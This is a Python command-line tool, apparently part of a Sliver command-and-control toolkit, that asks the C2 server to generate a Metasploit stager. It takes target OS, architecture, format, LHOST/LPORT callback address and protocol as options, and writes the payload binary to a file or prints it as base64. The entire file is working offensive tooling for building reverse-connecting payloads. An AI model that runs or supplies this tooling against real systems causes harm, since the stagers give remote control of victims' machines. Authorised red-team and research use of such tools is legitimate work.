#!/usr/bin/env python3
"""Generate a Metasploit stager on the server (requires MSF on server)."""

import argparse, asyncio, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
import base64
from google.protobuf.json_format import MessageToDict
from tools._client import get_client

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

def build_parser():
    p = argparse.ArgumentParser(description="Generate a Metasploit stager (requires MSF on the server).")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--arch", required=True, help="CPU architecture (e.g. x86, x64)")
    p.add_argument("--format", required=True, dest="fmt", help="Binary format")
    p.add_argument("--host", required=True, help="LHOST")
    p.add_argument("--port", required=True, type=int, help="LPORT")
    p.add_argument("--os", required=True, dest="os_target", help="Target OS (e.g. windows, linux)")
    p.add_argument("--protocol", default="TCP", choices=["TCP", "HTTP", "HTTPS"], help="Stage protocol (default: TCP)")
    p.add_argument("--badchars", nargs="*", default=None, help="Bad characters to avoid")
    p.add_argument("--output", default=None, help="Save stager binary to this file")
    return p

async def run(args):
    from sliver.protobuf import client_pb2
    proto_map = {"TCP": client_pb2.TCP, "HTTP": client_pb2.HTTP, "HTTPS": client_pb2.HTTPS}
    client = await get_client(args.config) if args.config else await get_client()
    result = await client.generate_msf_stager(
        arch=args.arch, format=args.fmt, host=args.host, port=args.port,
        os=args.os_target, protocol=proto_map.get(args.protocol.upper(), client_pb2.TCP),
        badchars=args.badchars,
    )
    d = _pb(result)
    if result.Data:
        if args.output:
            with open(args.output, "wb") as f:
                f.write(result.Data)
            d["Data"] = f"<saved to {args.output}, {len(result.Data)} bytes>"
        else:
            d["Data"] = base64.b64encode(result.Data).decode()
    print(json.dumps(d, indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
